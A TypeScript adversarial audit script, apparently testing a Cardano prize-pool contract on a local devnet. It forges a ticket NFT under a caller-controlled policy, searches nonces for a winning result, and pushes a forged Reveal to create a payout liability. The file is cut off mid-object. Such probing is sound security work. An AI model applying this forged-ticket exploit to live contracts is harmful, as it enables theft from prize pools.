/**
 * Agent A — forged-ticket lifecycle probe (local Yaci only).
 *
 * One isolated transaction creates a PrizeDatum and ticket NFT through the
 * real B1 TicketIssued validator, using a caller-controlled native ticket
 * policy distinct from the Pool authority policy. The canonical MintPolicy,
 * Counter and Treasury are intentionally absent.
 *
 * The test then attempts a winning Reveal using a self-authored BeaconReady
 * PrizeDatum (no SyncBeacon/Registry reference). It is designed to determine
 * whether the forged ticket can crystallize a B1 pending liability.
 *
 * This is adversarial evidence only; no production policy or Reveal semantics
 * are changed by this trace.
 */

import {
  CML, Constr, Data, Lucid, Blockfrost, getAddressDetails, scriptFromNative,
  mintingPolicyToId, validatorToScriptHash, validatorToAddress,
  type Script, type UTxO,
} from '@lucid-evolution/lucid'
import { createHash } from 'node:crypto'
import { readFileSync, writeFileSync } from 'node:fs'

import { buildScriptsFromLucid } from '../../src/loadValidator'
import { createCardanoExecutionAdapter } from '../../Adapter/CARDANO/runtime/CardanoExecutionAdapter'
import {
  defaultPrizeTable,
  generateSymbols,
  classifyRowTier,
  rowPayoutTotal,
} from '../../src/gameRules'
import {
  deriveBeacon,
  deriveSymbolsSeed,
  deriveTicketSeed,
  encodeBeaconTarget,
  field,
  fromHex,
  playerCommitment,
  sha256,
  ticketCommitment,
  toHex,
} from '../../src/beacon'
import {
  assertCardanoObservedTransitionBinding,
  type CardanoObservedTransitionEvidence,
} from '../../Adapter/CARDANO/observation/CardanoObservedTransitionEvidence'
import {
  assertExecutableLiquidityMatchesAuthenticatedPool,
  type ExecutableLiquidityObservation,
} from '../../Adapter/CARDANO/observation/ExecutableLiquidityObservation'

const API = 'http://127.0.0.1:8080/api/v1'
const SEED =
  'test test test test test test test test test test test test test test test test test test test test test test test sauce'

const PRICE_USDM = 100n
const TOTAL_LIQUIDITY_USDM = 100_000n
const TICKET_NAME_HEX = '52462d5245414c2d52455645414c'
const ORACLE_STATE_POLICY_ID = '00'.repeat(28)
const ORACLE_STATE_TOKEN_NAME_HEX = '4f5241434c45'
const MAINCHAIN_REF = new Uint8Array(32)
const MATERIOS_CONTEXT = new Uint8Array(32)
const GAME_VERSION = new TextEncoder().encode('V1')

type NativeScript = { type: 'sig'; keyHash: string } | {
  type: 'all' | 'any'
  scripts: NativeScript[]
}

function nativePolicy(lucid: any, keyHash: string): Script {
  return scriptFromNative({
    type: 'all',
    scripts: [{ type: 'sig', keyHash }],
  } as NativeScript)
}

function callerControlledTicketPolicy(lucid: any, keyHash: string): Script {
  return scriptFromNative({
    type: 'any',
    scripts: [{ type: 'sig', keyHash }],
  } as NativeScript)
}

function sameAssetsForAudit(a: Record<string, bigint>, b: Record<string, bigint>): boolean {
  const normalize = (value: Record<string, bigint>) => Object.entries(value)
    .map(([k, v]) => [k, v.toString()] as [string, string])
    .sort(([left], [right]) => left.localeCompare(right))
  return JSON.stringify(normalize(a)) === JSON.stringify(normalize(b))
}

/**
 * Match the already-published Prize and B1 scripts to reference witnesses only.
 * This mirrors the bounded CML witness qualification used by the EXPIRE trace.
 */
async function completeWithReferenceScriptWitnesses<T>(
  expectedScriptHashes: string[],
  build: () => Promise<T>,
): Promise<T> {
  const expected = new Set(expectedScriptHashes.map((hash) => hash.toLowerCase()))
  const witnessClass = CML.PlutusScriptWitness as unknown as {
    new_script: (script: any) => any
    new_ref: (hash: any) => any
  }
  if (typeof witnessClass.new_ref !== 'function') {
    throw new Error('CML PlutusScriptWitness.new_ref is unavailable in the pinned Lucid runtime')
  }
  const descriptor = Object.getOwnPropertyDescriptor(witnessClass, 'new_script')
  if (!descriptor || typeof descriptor.value !== 'function') {
    throw new Error('CML PlutusScriptWitness.new_script is not patchable for the bounded reference-witness probe')
  }
  const originalNewScript = descriptor.value as (script: any) => any
  const referenced = new Set<string>()

  Object.defineProperty(witnessClass, 'new_script', {
    ...descriptor,
    value: (script: any) => {
      const hash = script.hash()
      const hashHex = hash.to_hex().toLowerCase()
      if (!expected.has(hashHex)) {
        return originalNewScript.call(witnessClass, script)
      }
      referenced.add(hashHex)
      console.log(JSON.stringify({
        revealReferenceWitnessIntercepted: hashHex,
        scriptBytes: typeof script.to_bytes === 'function' ? script.to_bytes().length : null,
      }))
      return witnessClass.new_ref(hash)
    },
  })

  try {
    const result = await build()
    const missing = [...expected].filter((hash) => !referenced.has(hash))
    if (missing.length > 0) {
      throw new Error(
        'Lucid did not route every Reveal script through a reference witness: ' +
        missing.join(', '),
      )
    }
    console.log(JSON.stringify({
      revealReferenceWitnesses: 'CML.new_ref',
      referencedScriptHashes: [...referenced].sort(),
      inlineFallbackForExpectedScripts: false,
    }))
    return result
  } finally {
    Object.defineProperty(witnessClass, 'new_script', descriptor)
  }
}

function hashJson(value: unknown): string {
  return createHash('sha256')
    .update(JSON.stringify(value, (_key, v) => typeof v === 'bigint' ? v.toString() : v))
    .digest('hex')
}

function ref(u: UTxO): string {
  return u.txHash + '#' + u.outputIndex
}

function c(index: number, fields: any[] = []): any {
  return new Constr(index, fields)
}

function prizeDatum(
  ticketPolicyId: string,
  prizePoolHash: string,
  playerCommitmentHex: string,
  commitmentHex: string,
  ticketNonce: bigint,
  beaconValueHex: string,
  issuedAt: bigint,
  expiresAt: bigint,
): any {
  return c(0, [
    ticketPolicyId,
    TICKET_NAME_HEX,
    playerCommitmentHex,
    PRICE_USDM,
    commitmentHex,
    toHex(GAME_VERSION),
    ticketNonce,
    0n,
    '',
    '',
    c(0),
    '',
    0n,
    c(0, [0n, 0n, toHex(MAINCHAIN_REF), toHex(GAME_VERSION)]),
    c(1),
    beaconValueHex,
    '11'.repeat(32),
    toHex(MATERIOS_CONTEXT),
    prizePoolHash,
    issuedAt,
    expiresAt,
    0n,
    0n,
  ])
}

function poolDatum(prizeHash: string, liquidity: bigint, reserve: bigint, count: bigint, liabilities: bigint): any {
  return c(0, [
    liquidity,
    liabilities,
    reserve,
    count,
    0n,
    10_000n,
    0n,
    prizeHash,
  ])
}

function wait(ms: number): Promise<void> {
  return new Promise((resolve) => setTimeout(resolve, ms))
}

async function waitFor<T>(
  fn: () => Promise<T>,
  predicate: (value: T) => boolean,
  label: string,
): Promise<T> {
  for (let i = 0; i < 30; i += 1) {
    const value = await fn()
    if (predicate(value)) return value
    await wait(1000)
  }
  throw new Error('Timed out waiting for ' + label)
}

const wallet = JSON.parse(
  readFileSync('/tmp/immortal-yaci-test-wallet.json', 'utf8'),
)
const provider = new Blockfrost(API, '')
const latestBlock = await (await fetch(API + '/blocks/latest')).json() as {
  slot: number
  time: number
}
if (
  !Number.isSafeInteger(latestBlock.slot) ||
  latestBlock.slot < 0 ||
  !Number.isSafeInteger(latestBlock.time) ||
  latestBlock.time <= 0
) {
  throw new Error('Yaci /blocks/latest lacks slot/time: ' + JSON.stringify(latestBlock))
}
const latestBlockTimeMs = latestBlock.time < 100_000_000_000
  ? latestBlock.time * 1000
  : latestBlock.time
if (!Number.isSafeInteger(latestBlockTimeMs) || latestBlockTimeMs <= 0) {
  throw new Error('Yaci /blocks/latest has invalid normalized time: ' + JSON.stringify(latestBlock))
}
const devnetSlotConfig = {
  zeroTime: latestBlockTimeMs,
  zeroSlot: latestBlock.slot,
  slotLength: 1000,
}

const protocolParameters = await provider.getProtocolParameters()
const jsonReplacer = (_key: string, value: unknown) =>
  typeof value === 'bigint' ? value.toString() : value
console.log(JSON.stringify({
  protocolParametersCostModelLengths: Object.fromEntries(
    Object.entries(protocolParameters.costModels ?? {}).map(([k, v]) => [k, Array.isArray(v) ? v.length : typeof v]),
  ),
  devnetSlotConfig,
}, null, 2))

type EvaluationUTxO = {
  txHash: string
  outputIndex: number
  address: string
  assets: Record<string, bigint>
  datumHash?: string | null
  datum?: string | null
  scriptRef?: { type: string; script: string } | null
}
type EvaluationRedeemer = {
  redeemer_tag: string
  redeemer_index: number
  ex_units: { mem: number; steps: number }
}
type YaciEvaluationResponse = {
  fault?: unknown
  result?: { EvaluationResult?: Record<string, { memory: number; steps: number }> }
  message?: string
}

const EX_UNITS_SAFETY_MARGIN_BPS = 100
const EX_UNITS_DENOMINATOR = 10_000n
const evaluationCalls: EvaluationRedeemer[][] = []

function withExUnitsSafetyMargin(value: number): number {
  if (!Number.isSafeInteger(value) || value < 0) {
    throw new Error('Yaci returned invalid execution units: ' + String(value))
  }
  return Number(
    (BigInt(value) * (EX_UNITS_DENOMINATOR + BigInt(EX_UNITS_SAFETY_MARGIN_BPS))
      + EX_UNITS_DENOMINATOR - 1n) / EX_UNITS_DENOMINATOR,
  )
}

async function evaluateYaciTx(
  tx: string,
  additionalUTxOs: EvaluationUTxO[] = [],
): Promise<EvaluationRedeemer[]> {
  const cbor = tx.startsWith('0x') ? tx.slice(2) : tx
  if (!/^[0-9a-fA-F]+$/.test(cbor) || cbor.length % 2 !== 0) {
    throw new Error('Yaci received invalid transaction CBOR: ' + cbor.slice(0, 80))
  }

  const additionalUtxoSet = additionalUTxOs.map((utxo) => [
    { txId: utxo.txHash, index: utxo.outputIndex },
    {
      address: utxo.address,
      value: {
        ada: { lovelace: Number(utxo.assets.lovelace ?? 0n) },
        ...Object.entries(utxo.assets)
          .filter(([unit]) => unit !== 'lovelace')
          .reduce<Record<string, Record<string, number>>>((assets, [unit, amount]) => {
            const policyId = unit.slice(0, 56)
            const assetName = unit.slice(56)
            assets[policyId] ??= {}
            assets[policyId][assetName] = Number(amount)
            return assets
          }, {}),
      },
      ...(utxo.datumHash ? { datumHash: utxo.datumHash } : {}),
      ...(utxo.datum ? { datum: utxo.datum } : {}),
      ...(utxo.scriptRef
        ? {
            script: {
              [utxo.scriptRef.type === 'PlutusV1'
                ? 'plutus:v1'
                : utxo.scriptRef.type === 'PlutusV3'
                  ? 'plutus:v3'
                  : 'plutus:v2']: utxo.scriptRef.script,
            },
          }
        : {}),
    },
  ])

  const response = await fetch(API + '/utils/txs/evaluate/utxos', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      cbor,
      ...(additionalUtxoSet.length ? { additionalUtxoSet } : {}),
    }),
  })
  const raw = await response.text()
  let parsed: YaciEvaluationResponse
  try {
    parsed = JSON.parse(raw) as YaciEvaluationResponse
  } catch {
    parsed = { message: raw }
  }
  if (!response.ok || parsed.fault || !parsed.result?.EvaluationResult) {
    throw new Error('Yaci Reveal evaluation failed (HTTP ' + response.status + '): ' + raw.slice(0, 3500))
  }
  return Object.entries(parsed.result.EvaluationResult).map(([pointer, data]) => {
    const [redeemer_tag, redeemer_index] = pointer.split(':')
    return {
      redeemer_tag,
      redeemer_index: Number(redeemer_index),
      ex_units: { mem: Number(data.memory), steps: Number(data.steps) },
    }
  })
}

const providerWithEvaluation = provider as Blockfrost & {
  evaluateTx: (tx: string, additionalUTxOs?: EvaluationUTxO[]) => Promise<EvaluationRedeemer[]>
}
providerWithEvaluation.evaluateTx = async (tx, additionalUTxOs = []) => {
  const measured = await evaluateYaciTx(tx, additionalUTxOs)
  const budgeted = measured.map((redeemer) => ({
    ...redeemer,
    ex_units: {
      mem: withExUnitsSafetyMargin(redeemer.ex_units.mem),
      steps: withExUnitsSafetyMargin(redeemer.ex_units.steps),
    },
  }))
  if (budgeted.some((x) =>
    x.redeemer_tag !== 'spend' ||
    !Number.isSafeInteger(x.redeemer_index) ||
    x.redeemer_index < 0
  )) {
    throw new Error('Yaci Reveal expected valid spending redeemers; got ' + JSON.stringify(budgeted))
  }
  evaluationCalls.push(budgeted)
  console.log(JSON.stringify({
    yaciEvaluation: 'reveal-harness',
    measured,
    budgeted,
    safetyMarginBps: EX_UNITS_SAFETY_MARGIN_BPS,
  }))
  return budgeted
}

const lucid = await Lucid(providerWithEvaluation, 'Preprod', {
  slotConfig: devnetSlotConfig,
})
lucid.selectWallet.fromSeed(SEED)

const referenceLucid = await Lucid(providerWithEvaluation, 'Preprod', {
  slotConfig: devnetSlotConfig,
})
referenceLucid.selectWallet.fromSeed(SEED, { accountIndex: 1 })

const address = await lucid.wallet().address()
const referenceAddress = await referenceLucid.wallet().address()
if (referenceAddress === address) {
  throw new Error('reference-script receiver must be isolated from the spending wallet')
}
const details = getAddressDetails(address)
const keyHash = details.paymentCredential && details.paymentCredential.hash
if (!keyHash) throw new Error('test wallet has no payment key hash')

const testPolicy = nativePolicy(lucid, keyHash)
const testPolicyId = mintingPolicyToId(testPolicy)
const attackerTicketPolicy = callerControlledTicketPolicy(lucid, keyHash)
const attackerTicketPolicyId = mintingPolicyToId(attackerTicketPolicy)
if (attackerTicketPolicyId === testPolicyId) {
  throw new Error('attacker ticket policy unexpectedly aliases the Pool authority policy')
}
const poolTokenNameHex = '504f4f4c'
const liquidityTokenNameHex = '5553444d'
const poolUnit = testPolicyId + poolTokenNameHex
const liquidityUnit = testPolicyId + liquidityTokenNameHex
const ticketUnit = attackerTicketPolicyId + TICKET_NAME_HEX

const scripts = buildScriptsFromLucid(
  {
    ...lucid,
    utils: {
      validatorToScriptHash,
      mintingPolicyToId,
      validatorToAddress: (script: Script) => validatorToAddress('Preprod', script),
    },
  },
  defaultPrizeTable,
  keyHash,
  ORACLE_STATE_POLICY_ID,
  ORACLE_STATE_TOKEN_NAME_HEX,
  testPolicyId,
  poolTokenNameHex,
)

if (!scripts.prizeAddress || !scripts.b1PrizePoolAddress) {
  throw new Error('failed to derive Prize/B1PrizePool addresses')
}

const issuedAt = BigInt(Date.now())
const expiresAt = issuedAt + 3_600_000n

const beaconValue = await deriveBeacon(
  0,
  0,
  MAINCHAIN_REF,
  fromHex('11'.repeat(32)),
  MATERIOS_CONTEXT,
  GAME_VERSION,
)

// The caller knows the secret and controls the datum at the public Prize
// address. Search a small nonce range for a winning result before issuing the
// forged ticket. This is possible because the unauthorized path does not bind
// the ticket to the canonical MintPolicy or require an authenticated Registry
// transition to BeaconReady.
let winningFixture: {
  ticketNonce: bigint
  playerSecret: Uint8Array
  playerCommitmentHex: string
  commitmentHex: string
  symbols: Uint8Array
  expectedResult: Uint8Array
  row1Tier: number
  row2Tier: number
  payout: bigint
  prizeTier: number
} | null = null

for (let nonce = 1; nonce <= 256; nonce += 1) {
  const ticketNonce = BigInt(nonce)
  const playerSecret = fromHex(nonce.toString(16).padStart(64, '0'))
  const playerCommitmentHex = toHex(
    await playerCommitment(0, nonce, playerSecret),
  )
  const commitmentHex = toHex(
    await ticketCommitment(
      new TextEncoder().encode('RF-REAL-REVEAL'),
      fromHex(playerCommitmentHex),
      GAME_VERSION,
      nonce,
      Number(PRICE_USDM),
      encodeBeaconTarget({
        networkId: 0,
        round: 0,
        mainchainRef: MAINCHAIN_REF,
        version: GAME_VERSION,
      }),
    ),
  )
  const ticketSeed = await deriveTicketSeed(
    0,
    nonce,
    playerSecret,
    beaconValue,
    GAME_VERSION,
  )
  const symbolsSeed = await deriveSymbolsSeed(ticketSeed)
  const symbols = await generateSymbols(symbolsSeed)
  const digest = await sha256(symbolsSeed)
  const expectedResult = await sha256(
    new Uint8Array([...field(digest), ...field(symbols)]),
  )
  const row1Tier = classifyRowTier(symbols.slice(0, 3))
  const row2Tier = classifyRowTier(symbols.slice(3, 6))
  const payout = BigInt(
    rowPayoutTotal(defaultPrizeTable, row1Tier, row2Tier, Number(PRICE_USDM)),
  )
  if (payout > 0n) {
    winningFixture = {
      ticketNonce,
      playerSecret,
      playerCommitmentHex,
      commitmentHex,
      symbols,
      expectedResult,
      row1Tier,
      row2Tier,
      payout,
      prizeTier: Math.max(row1Tier, row2Tier),
    }
    break
  }
}
if (!winningFixture) throw new Error('no winning nonce found in bounded search')
const {
  ticketNonce,
  playerSecret,
  playerCommitmentHex,
  commitmentHex,
  symbols,
  expectedResult,
  row1Tier,
  row2Tier,
  payout,
  prizeTier,
} = winningFixture

const prePrizeDatum = prizeDatum(
  attackerTicketPolicyId,
  scripts.b1PrizePoolHash,
  playerCommitmentHex,
  commitmentHex,
  ticketNonce,
  toHex(beaconValue),
  issuedAt,
  expiresAt,
)

const postPrizeDatum = c(0, [
  attackerTicketPolicyId,
  TICKET_NAME_HEX,
  playerCommitmentHex,
  PRICE_USDM,
  commitmentHex,
  toHex(GAME_VERSION),
  ticketNonce,
  payout,
  '',
  '',
  c(1),
  toHex(expectedResult),
  BigInt(prizeTier),
  c(0, [0n, 0n, toHex(MAINCHAIN_REF), toHex(GAME_VERSION)]),
  c(1),
  toHex(beaconValue),
  '11'.repeat(32),
  toHex(MATERIOS_CONTEXT),
  scripts.b1PrizePoolHash,
  issuedAt,
  expiresAt,
  BigInt(row1Tier),
  BigInt(row2Tier),
])

const initialPoolDatum = poolDatum(
  scripts.prizeHash,
  TOTAL_LIQUIDITY_USDM,
  0n,
  0n,
  0n,
)
const issuedPoolDatum = poolDatum(
  scripts.prizeHash,
  TOTAL_LIQUIDITY_USDM,
  PRICE_USDM,
  1n,
  0n,
)
const postPoolDatum = poolDatum(
  scripts.prizeHash,
  TOTAL_LIQUIDITY_USDM,
  0n,
  0n,
  payout,
)

// Bootstrap only the B1 Pool. The ticket/PrizeDatum must be admitted
// through the real B1 TicketIssued spending transition below.
const bootstrap = await lucid
  .newTx()
  .mintAssets(
    {
      [poolUnit]: 1n,
      [liquidityUnit]: TOTAL_LIQUIDITY_USDM,
    },
    Data.void(),
  )
  .attach.MintingPolicy(testPolicy)
  .pay.ToContract(
    scripts.b1PrizePoolAddress,
    { kind: 'inline', value: Data.to(initialPoolDatum) },
    {
      lovelace: 5_000_000n,
      [poolUnit]: 1n,
      [liquidityUnit]: TOTAL_LIQUIDITY_USDM,
    },
  )
  .addSigner(address)
  .complete()

const bootstrapSigned = await bootstrap.sign.withWallet().complete()
const bootstrapHash = await bootstrapSigned.submit()
await lucid.awaitTx(bootstrapHash)

const initialPoolUtxos = await waitFor(
  () => lucid.utxosAt(scripts.b1PrizePoolAddress as string),
  (xs) => xs.some((u) => u.txHash === bootstrapHash && u.assets[poolUnit] === 1n),
  'initial B1PrizePool UTxO',
)
const initialPoolUtxo = initialPoolUtxos.find(
  (u) => u.txHash === bootstrapHash && u.assets[poolUnit] === 1n,
) as UTxO

// Unauthorized Issue attempt: caller-controlled ticket policy, no canonical
// MintPolicy, Counter input, or Treasury receipt. The Pool Value is preserved.
const issue = await lucid
  .newTx()
  .collectFrom([initialPoolUtxo], c(1, [PRICE_USDM]))
  .attach.SpendingValidator(scripts.b1PrizePool as Script)
  .mintAssets({ [ticketUnit]: 1n }, Data.void())
  .attach.MintingPolicy(attackerTicketPolicy)
  .pay.ToContract(
    scripts.b1PrizePoolAddress as string,
    { kind: 'inline', value: Data.to(issuedPoolDatum) },
    initialPoolUtxo.assets,
  )
  .pay.ToContract(
    scripts.prizeAddress as string,
    { kind: 'inline', value: Data.to(prePrizeDatum) },
    { lovelace: 3_000_000n },
  )
  .pay.ToAddress(address, {
    lovelace: 3_000_000n,
    [ticketUnit]: 1n,
  })
  .addSigner(address)
  .complete()
const issueSigned = await issue.sign.withWallet().complete()
const issueHash = await issueSigned.submit()
await lucid.awaitTx(issueHash)

const prizeUtxos = await waitFor(
  () => lucid.utxosAt(scripts.prizeAddress as string),
  (xs) => xs.some((u) => u.txHash === issueHash && u.assets.lovelace === 3_000_000n),
  'caller-policy PrizeDatum UTxO from TicketIssued',
)
const callerTicketUtxos = await waitFor(
  () => lucid.utxosAt(address),
  (xs) => xs.some((u) => u.assets[ticketUnit] === 1n),
  'caller-owned fake ticket NFT from TicketIssued',
)
const poolUtxos = await waitFor(
  () => lucid.utxosAt(scripts.b1PrizePoolAddress as string),
  (xs) => xs.some((u) => u.txHash === issueHash && u.assets[poolUnit] === 1n),
  'continuing B1PrizePool UTxO from TicketIssued',
)
const prizeUtxo = prizeUtxos.find(
  (u) => u.txHash === issueHash && u.assets.lovelace === 3_000_000n,
) as UTxO
const callerTicketUtxo = callerTicketUtxos.find(
  (u) => u.assets[ticketUnit] === 1n,
) as UTxO
const poolUtxo = poolUtxos.find(
  (u) => u.txHash === issueHash && u.assets[poolUnit] === 1n,
) as UTxO
if (!callerTicketUtxo || !sameAssetsForAudit(initialPoolUtxo.assets, poolUtxo.assets)) {
  throw new Error('TicketIssued failed to deliver the caller-owned fake NFT or changed the physical Pool Value')
}

// Real-ledger executable-liquidity correlation witness.
// This fixture's liquidity asset is deliberately a 1:1 USDM test asset, so
// the authenticated fixture valuation is the exact observed quantity.
// It is NOT a substitute for production Economic.poolUsdmValue oracle
// valuation; the latter remains an explicit conformance requirement.
const poolRef = ref(poolUtxo)
const fixturePoolUsdmValue = poolUtxo.assets[liquidityUnit] ?? 0n
const executableLiquidityObservation: ExecutableLiquidityObservation = {
  observationReference: 'RF10-RF11-YACI-POOL-LIQUIDITY-' + poolRef,
  observedAt: BigInt(Date.now()),
  sourceInputReferences: [poolRef],
  utxos: [{
    txHash: poolUtxo.txHash,
    index: poolUtxo.outputIndex,
    usdmValue: fixturePoolUsdmValue,
    spendable: true,
    ringFenced: false,
  }],
  declaredUsdmLiquidity: fixturePoolUsdmValue,
}
assertExecutableLiquidityMatchesAuthenticatedPool(
  executableLiquidityObservation,
  poolRef,
  fixturePoolUsdmValue,
)

const preStateFingerprint = hashJson({
  prizeRef: ref(prizeUtxo),
  prizeDatum: prizeUtxo.datum,
  poolRef: ref(poolUtxo),
  poolDatum: poolUtxo.datum,
})

// Publish the two validator scripts as reference-script UTxOs before building Reveal.
const prizeReferenceTx = await lucid
  .newTx()
  .pay.ToAddressWithData(
    referenceAddress,
    undefined,
    { lovelace: 2_000_000n },
    scripts.prizeValidator as Script,
  )
  .complete({ localUPLCEval: false })
const prizeReferenceSigned = await prizeReferenceTx.sign.withWallet().complete()
const prizeReferenceHash = await prizeReferenceSigned.submit()
await lucid.awaitTx(prizeReferenceHash)

const poolReferenceTx = await lucid
  .newTx()
  .pay.ToAddressWithData(
    referenceAddress,
    undefined,
    { lovelace: 2_000_000n },
    scripts.b1PrizePool as Script,
  )
  .complete({ localUPLCEval: false })
const poolReferenceSigned = await poolReferenceTx.sign.withWallet().complete()
const poolReferenceHash = await poolReferenceSigned.submit()
await lucid.awaitTx(poolReferenceHash)

const referenceUtxos = await referenceLucid.utxosAt(referenceAddress)
const prizeReferenceUtxo = referenceUtxos.find((u) => u.txHash === prizeReferenceHash)
const poolReferenceUtxo = referenceUtxos.find((u) => u.txHash === poolReferenceHash)
if (!prizeReferenceUtxo || !poolReferenceUtxo) {
  throw new Error('reference-script UTxOs were not materialized on Yaci')
}
// Some provider versions rehydrate a valid reference-script output without
// decoding scriptRef. Restore only the already-known script bytes on the local
// UTxO object; the selected output remains the exact Yaci ledger output.
const prizeReferenceInput = {
  ...prizeReferenceUtxo,
  scriptRef: (prizeReferenceUtxo as any).scriptRef ?? scripts.prizeValidator,
}
const poolReferenceInput = {
  ...poolReferenceUtxo,
  scriptRef: (poolReferenceUtxo as any).scriptRef ?? scripts.b1PrizePool,
}

const expectedPrizeHash = validatorToScriptHash(scripts.prizeValidator as Script)
const expectedPoolHash = validatorToScriptHash(scripts.b1PrizePool as Script)
if (validatorToScriptHash((prizeReferenceInput as any).scriptRef) !== expectedPrizeHash) {
  throw new Error('PrizeValidator reference script hash mismatch')
}
if (validatorToScriptHash((poolReferenceInput as any).scriptRef) !== expectedPoolHash) {
  throw new Error('B1PrizePool reference script hash mismatch')
}

const revealEvaluationStart = evaluationCalls.length
const reveal = await completeWithReferenceScriptWitnesses(
  [
    validatorToScriptHash(scripts.prizeValidator as Script),
    validatorToScriptHash(scripts.b1PrizePool as Script),
  ],
  () => lucid
    .newTx()
    .readFrom([prizeReferenceInput, poolReferenceInput])
    .attach.SpendingValidator(scripts.prizeValidator as Script)
    .attach.SpendingValidator(scripts.b1PrizePool as Script)
    .collectFrom([prizeUtxo], c(1, [toHex(playerSecret)]))
    .collectFrom([poolUtxo], c(2, [PRICE_USDM]))
    .pay.ToContract(
      scripts.prizeAddress as string,
      { kind: 'inline', value: Data.to(postPrizeDatum) },
      prizeUtxo.assets,
    )
    .pay.ToContract(
      scripts.b1PrizePoolAddress as string,
      { kind: 'inline', value: Data.to(postPoolDatum) },
      poolUtxo.assets,
    )
    .addSigner(address)
    .validTo(Number(expiresAt))
    .complete({ localUPLCEval: false }),
)

let signedReveal: any = null
/*
 * Audit harness only: this trace measures a real Yaci ledger realization.
 * It is not the production economic-admission path. Production economic
 * orchestrators must use submitEconomic() with an authoritative witness.
 */
const executionAdapter = createCardanoExecutionAdapter({
  signTx: async (tx: unknown) => {
    signedReveal = await (tx as any).sign.withWallet().complete()
    return signedReveal
  },
  submitTx: async (signedTx: unknown) => (signedTx as any).submit(),
})
const submission = await executionAdapter.submitInfrastructure(reveal)
const txHash = submission.transactionRef
if (!signedReveal) throw new Error('Adapter did not retain the signed Reveal for replay evidence')
const revealEvaluation = evaluationCalls.slice(revealEvaluationStart)
const revealEvaluations = revealEvaluation.at(-1) ?? []
if (
  revealEvaluations.length !== 2 ||
  revealEvaluations.some((x) => x.redeemer_tag !== 'spend') ||
  new Set(revealEvaluations.map((x) => x.redeemer_index)).size !== 2
) {
  throw new Error('Reveal must be evaluated by Yaci with exactly two distinct spending redeemers; got ' + JSON.stringify(revealEvaluations))
}
console.log(JSON.stringify({
  revealLedgerEvaluator: 'yaci-ogmios',
  revealSpendingRedeemers: revealEvaluations,
  yaciEvaluationCallCount: revealEvaluation.length,
}))
const txCbor = typeof signedReveal.toCBOR === 'function'
  ? signedReveal.toCBOR()
  : Buffer.from(signedReveal.toTransaction().to_bytes()).toString('hex')
const txBytes = Buffer.from(txCbor, 'hex').length
console.log(JSON.stringify({
  revealSerializedBytes: txBytes,
  maxTxSize: protocolParameters.maxTxSize ?? null,
  belowMaxTxSize: typeof protocolParameters.maxTxSize === 'number'
    ? txBytes <= protocolParameters.maxTxSize
    : null,
  prizeReference: prizeReferenceHash + '#0',
  poolReference: poolReferenceHash + '#0',
}, null, 2))
if (typeof protocolParameters.maxTxSize === 'number' && txBytes > protocolParameters.maxTxSize) {
  throw new Error(`Reveal transaction remains over maxTxSize: ${txBytes} > ${protocolParameters.maxTxSize}`)
}
writeFileSync(
  'audit/yaci-evidence/reveal-tx.cbor',
  Buffer.from(txCbor, 'hex'),
)
writeFileSync(
  'audit/yaci-evidence/reveal-protocol-parameters.json',
  JSON.stringify(protocolParameters, jsonReplacer, 2),
)
await lucid.awaitTx(txHash)

const postPrizeUtxos = await waitFor(
  () => lucid.utxosAt(scripts.prizeAddress as string),
  (xs) => xs.some((u) => u.txHash === txHash && u.assets.lovelace === 3_000_000n),
  'revealed PrizeDatum UTxO',
)
const postPoolUtxos = await waitFor(
  () => lucid.utxosAt(scripts.b1PrizePoolAddress as string),
  (xs) => xs.some((u) => u.txHash === txHash && u.assets[poolUnit] === 1n),
  'revealed B1PrizePool UTxO',
)
const postPrize = postPrizeUtxos.find((u) => u.txHash === txHash && u.assets.lovelace === 3_000_000n) as UTxO
const callerTicketAfterReveal = await lucid.utxosAt(address)
const callerStillOwnsTicket = callerTicketAfterReveal.some(
  (u) => u.assets[ticketUnit] === 1n,
)
if (!callerStillOwnsTicket) throw new Error('Reveal unexpectedly consumed caller-owned ticket NFT')
const postPool = postPoolUtxos.find((u) => u.txHash === txHash && u.assets[poolUnit] === 1n) as UTxO

const postStateFingerprint = hashJson({
  prizeRef: ref(postPrize),
  prizeDatum: postPrize.datum,
  poolRef: ref(postPool),
  poolDatum: postPool.datum,
})

const actionFingerprint = hashJson({
  actionClass: 'REVEAL',
  ticketInput: ref(prizeUtxo),
  poolInput: ref(poolUtxo),
  ticketPolicyId: attackerTicketPolicyId,
  ticketNameHex: TICKET_NAME_HEX,
  priceUsdm: PRICE_USDM,
  payout,
  row1Tier,
  row2Tier,
  prizeTier,
  resultHex: toHex(expectedResult),
})

const evidence: CardanoObservedTransitionEvidence = {
  evidenceId: hashJson({
    fixtureId: 'AGENT-A-FORGED-TICKET-REVEAL-001',
    actionFingerprint,
    preStateFingerprint,
    postStateFingerprint,
    transactionRef: txHash,
  }),
  fixtureId: 'AGENT-A-FORGED-TICKET-REVEAL-001',
  actionClass: 'REVEAL',
  environment: 'local-yaci-devnet',
  preStateObservationFingerprint: preStateFingerprint,
  postStateObservationFingerprint: postStateFingerprint,
  actionObservationFingerprint: actionFingerprint,
  transactionRef: txHash,
}

assertCardanoObservedTransitionBinding(evidence, {
  actionClass: 'REVEAL',
  environment: 'local-yaci-devnet',
  preStateObservationFingerprint: preStateFingerprint,
  postStateObservationFingerprint: postStateFingerprint,
  actionObservationFingerprint: actionFingerprint,
  transactionRef: txHash,
})

let replayRejected = false
let replayError = ''
try {
  await signedReveal.submit()
} catch (error) {
  replayRejected = true
  replayError = error instanceof Error ? error.message : String(error)
}
if (!replayRejected) {
  throw new Error('stale/duplicate Reveal submission was unexpectedly accepted')
}

const txResponse = await fetch(API + '/txs/' + txHash + '/utxos')
if (!txResponse.ok) {
  throw new Error('Yaci tx/utxos query failed: ' + txResponse.status)
}
const txUtxos = await txResponse.json()

writeFileSync(
  'audit/yaci-evidence/reveal-transition.json',
  JSON.stringify({
    purpose: 'agent-a-forged-ticket-issue-to-reveal-local-yaci',
    bootstrapHash,
    ticketIssuedTransactionRef: issueHash,
    ticketPolicyBoundary: {
      poolAuthorityPolicyId: testPolicyId,
      callerTicketPolicyId: attackerTicketPolicyId,
      distinctPolicies: testPolicyId !== attackerTicketPolicyId,
      canonicalMintPolicyAttached: false,
      counterInputPresent: false,
      treasuryReceiptPresent: false,
      ticketAssetUnit: ticketUnit,
      prizeOutputCreatedByTicketIssued: true,
      ticketDeliveredToCallerWallet: true,
      callerTicketReference: ref(callerTicketUtxo),
      callerStillOwnsTicketAfterReveal: callerStillOwnsTicket,
      prizeOutputCarriesTicketNft: false,
      poolOutputCreatedByTicketIssued: true,
